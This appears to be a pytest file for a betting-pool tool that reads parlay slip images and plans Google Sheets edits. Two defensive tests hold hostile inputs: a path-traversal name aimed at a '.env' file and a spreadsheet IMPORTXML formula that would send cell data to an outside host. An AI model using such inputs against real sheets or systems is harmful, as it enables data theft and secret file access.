"""Tests for planning sheet writes. Nothing here touches Google or the Claude API."""
from pathlib import Path
from types import SimpleNamespace

from commish import sheet_write, slips


def make_round(odds=None):
    members = ["Billy", "Avery", "Quilan"]
    texts = ["Nabers over", "Vikings to cover", "Bears ML"]
    return {"round_label": "Week 5", "row": 56, "odds": odds, "week": 5, "round_number": 1,
            "legs": [{"member": m, "raw_text": t, "row": 58 + i, "result": "W"}
                     for i, (m, t) in enumerate(zip(members, texts))]}


def slip_leg(member, text, confidence=0.95, note=""):
    return {"member": member, "corrected_text": text, "confidence": confidence, "note": note}


def test_formulas_count_push_and_void_as_wins():
    formula = sheet_write.status_formula(6, 15)
    assert formula.startswith('=IF(COUNTIF($C$6:$C$15,"L")>0,"MISS",')
    assert all(f'COUNTIF($C$6:$C$15,"{letter}")' in formula for letter in "WPV")
    assert sheet_write.correct_formula(4) == (
        '=COUNTIFS(Picks!$A:$A,$B4,Picks!$C:$C,"W")+COUNTIFS(Picks!$A:$A,$B4,Picks!$C:$C,"P")'
        '+COUNTIFS(Picks!$A:$A,$B4,Picks!$C:$C,"V")')


def test_overhaul_plan_skips_cells_that_are_already_right():
    parsed = {"rounds": [make_round()], "members": ["Billy"]}
    cells = {("Picks", "D56"): "Parlay:", ("Picks", "E56"): None,
             ("Leaderboard", "C4"): sheet_write.correct_formula(4)}
    changes, dropdowns = sheet_write.plan_overhaul(parsed, lambda s, c: cells.get((s, c)))
    assert [(c["sheet"], c["cell"]) for c in changes] == [("Picks", "E56")]
    assert dropdowns == ["C58:C67"]
    # No planned change ever targets a result cell.
    assert not any(c["cell"].startswith("C") and c["sheet"] == "Picks" for c in changes)


def test_slip_plan_writes_only_confident_parseable_changes():
    slip = {"odds": 43166.0, "legs": [
        slip_leg("Billy", "Malik Nabers o56.5 rec yds"),
        slip_leg("Avery", "Vikings -3.5", confidence=0.5, note="two Vikings legs on the slip"),
        slip_leg("Quilan", "Bears ML"),                       # unchanged
        slip_leg("Nobody", "Chiefs ML"),
    ]}
    changes, skipped = slips.plan_round(make_round(), slip)
    assert [(c["cell"], c["old"], c["new"]) for c in changes] == [
        ("B58", "Nabers over", "Malik Nabers o56.5 rec yds"),
        ("D57", None, 43166),
    ]
    assert [member for member, _ in skipped] == ["Avery", "Nobody"]


def test_slip_plan_never_replaces_recorded_odds_or_accepts_lineless_text():
    slip = {"odds": 999, "legs": [slip_leg("Billy", "Malik Nabers over"), slip_leg("Avery", None, note="not on slip")]}
    changes, skipped = slips.plan_round(make_round(odds=43166), slip)
    assert changes == []
    assert len(skipped) == 2 and "no line" in skipped[0][1]


def test_slip_names():
    assert slips.slip_key("Week5_P1.png") == (5, 1, 1)
    assert slips.slip_key("Week5_P2.PNG") == (5, 1, 2)
    assert slips.slip_key("Week12.2_P1.jpg") == (12, 2, 1)
    assert slips.slip_key("week 3.png") == (3, 1, 1)
    for bad in ["notes.txt", "random.png", "Week5_P1.pdf", "Week5_final.png", "Weekend.png"]:
        assert slips.slip_key(bad) is None
    # A hostile Drive file name cannot point outside the slips folder.
    assert slips.safe_name("../../.env") == ".env" and slips.slip_key("../../.env") is None


def test_slip_text_can_never_become_a_spreadsheet_formula():
    for evil in ['=IMPORTXML("http://example.com/"&A1,"//a") o1.5', "+1.5 Bears", "-3.5 Vikings", "@SUM(1) o2.5"]:
        changes, skipped = slips.plan_round(make_round(), {"odds": None, "legs": [slip_leg("Billy", evil)]})
        assert changes == [] and "formula" in skipped[0][1]


def test_find_slips_groups_parts_in_order(tmp_path):
    for name in ["Week5_P2.png", "Week5_P1.png", "Week5.2_P1.jpg", "Week12.2_P1.png", "notes.txt"]:
        (tmp_path / name).write_bytes(b"x")
    found = slips.find_slips(tmp_path)
    assert {key: [p.name for p in paths] for key, paths in found.items()} == {
        (5, 1): ["Week5_P1.png", "Week5_P2.png"], (5, 2): ["Week5.2_P1.jpg"], (12, 2): ["Week12.2_P1.png"]}


def test_pull_slips_downloads_only_new_slip_files(tmp_path):
    from commish import drive
    (tmp_path / "Week5_P1.png").write_bytes(b"12345")  # already downloaded, same size
    listing = {"files": [
        {"id": "a", "name": "Week5_P1.png", "size": "5"},
        {"id": "b", "name": "Week5_P2.png", "size": "3"},
        {"id": "c", "name": "vacation.png", "size": "9"},
    ]}

    class FakeSession:
        def __init__(self):
            self.downloads = []

        def get(self, url, params=None, timeout=None):
            if url.endswith("/files"):
                return SimpleNamespace(status_code=200, json=lambda: listing, raise_for_status=lambda: None)
            self.downloads.append(url.rsplit("/", 1)[1])
            return SimpleNamespace(status_code=200, content=b"new", raise_for_status=lambda: None)

    session = FakeSession()
    downloaded, skipped, ignored = drive.pull_slips(session, "folder123", tmp_path)
    assert (downloaded, skipped, ignored) == (["Week5_P2.png"], ["Week5_P1.png"], ["vacation.png"])
    assert session.downloads == ["b"] and (tmp_path / "Week5_P2.png").read_bytes() == b"new"


def test_read_slip_sends_images_and_returns_the_tool_input(tmp_path):
    image = tmp_path / "Week5_P1.png"
    image.write_bytes(b"\x89PNG fake image bytes")
    answer = {"odds": None, "legs": [slip_leg("Billy", "Bears ML")]}
    sent = {}

    def create(**kwargs):
        sent.update(kwargs)
        block = SimpleNamespace(type="tool_use", name="submit_slip", input=answer)
        return SimpleNamespace(content=[block], stop_reason="tool_use")

    client = SimpleNamespace(messages=SimpleNamespace(create=create))
    assert slips.read_slip([Path(image)], make_round(), client=client, fresh=True) == answer
    content = sent["messages"][0]["content"]
    assert content[0]["type"] == "image" and content[0]["source"]["media_type"] == "image/png"
    assert "Billy: Nabers over" in content[-1]["text"]


def test_image_type_comes_from_the_bytes_not_the_name(tmp_path):
    assert slips.image_type(b"\x89PNG\r\n\x1a\n....") == "image/png"
    assert slips.image_type(b"\xff\xd8\xff\xe0....") == "image/jpeg"
    assert slips.image_type(b"RIFF\x00\x00\x00\x00WEBPVP8 ") == "image/webp"
    assert slips.image_type(b"hello") is None


def test_slip_plan_flags_a_line_that_differs_from_the_sheet():
    rnd = make_round()
    rnd["legs"][0]["raw_text"] = "Rams -3.5"
    changes, _ = slips.plan_round(rnd, {"odds": None, "legs": [slip_leg("Billy", "Rams -2.5")]})
    assert "LINE DIFFERS" in changes[0]["why"] and "-3.5 -> -2.5" in changes[0]["why"]
    # Adding a line where there was none is not flagged.
    changes, _ = slips.plan_round(make_round(), {"odds": None, "legs": [slip_leg("Billy", "Malik Nabers o56.5 rec yds")]})
    assert "LINE DIFFERS" not in changes[0]["why"]


def test_result_fixes_come_only_from_the_reviewed_file():
    parsed = {"rounds": [make_round()]}
    for leg in parsed["rounds"][0]["legs"]:
        leg["leg_id"] = "2026-w05-r1-" + leg["member"].lower()
    corrections = {
        "2026-w05-r1-billy": {"result": "L", "reason": "slip says lost"},
        "2026-w05-r1-avery": {"result": "W", "reason": "already right"},   # no change needed
        "2026-w05-r1-quilan": {"result": "maybe", "reason": "typo"},
        "2026-w99-r1-nobody": {"result": "W", "reason": "wrong id"},
    }
    changes, problems = sheet_write.plan_result_fixes(parsed, corrections)
    assert [(c["cell"], c["old"], c["new"]) for c in changes] == [("C58", "W", "L")]
    assert len(problems) == 2
    # Applying the same file to an already-corrected sheet plans nothing.
    parsed["rounds"][0]["legs"][0]["result"] = "L"
    assert sheet_write.plan_result_fixes(parsed, corrections)[0] == []


def test_grade_push_only_fills_blank_cells():
    rnd = make_round()
    for leg, result in zip(rnd["legs"], [None, "L", None]):
        leg["leg_id"] = "2026-w05-r1-" + leg["member"].lower()
        leg["result"] = result
    verdicts = {"2026-w05-r1-billy": {"verdict": "HIT"},
                "2026-w05-r1-avery": {"verdict": "HIT"},        # sheet already says L: untouched
                "2026-w05-r1-quilan": {"verdict": "NEEDS_REVIEW"}}
    changes, pushed, waiting = sheet_write.plan_grade_push({"rounds": [rnd]}, verdicts, {}, 5)
    assert [(c["cell"], c["old"], c["new"]) for c in changes] == [("C58", None, "W")]
    assert pushed == {"2026-w05-r1-billy": {"result": "W", "by": "agent"}}
    assert len(waiting) == 1 and "needs review" in waiting[0]
    # My review decision fills the cell the agent would not, and gets the credit.
    changes, pushed, waiting = sheet_write.plan_grade_push(
        {"rounds": [rnd]}, verdicts, {"2026-w05-r1-quilan": {"verdict": "VOID"}}, 5)
    assert ("C60", None, "V") in [(c["cell"], c["old"], c["new"]) for c in changes] and waiting == []
    assert pushed["2026-w05-r1-quilan"] == {"result": "V", "by": "review"}
    assert sheet_write.plan_grade_push({"rounds": [rnd]}, verdicts, {}, 6)[0] == []  # other weeks untouched


def test_pushed_grades_keep_their_credit_until_a_human_changes_them():
    from commish import sheet
    pushed = {"result": "W", "by": "agent"}
    assert sheet.final_verdict({"result": "W"}, {"verdict": "HIT"}, None, pushed) == ("HIT", "agent")
    # Someone changed the cell to L by hand afterwards: now it is a human result.
    assert sheet.final_verdict({"result": "L"}, {"verdict": "HIT"}, None, pushed) == ("MISS", "human")


def test_live_check_treats_numbers_and_blanks_sensibly():
    assert sheet_write._same(43166, "43166") and sheet_write._same("", None)
    assert not sheet_write._same("W", "L")
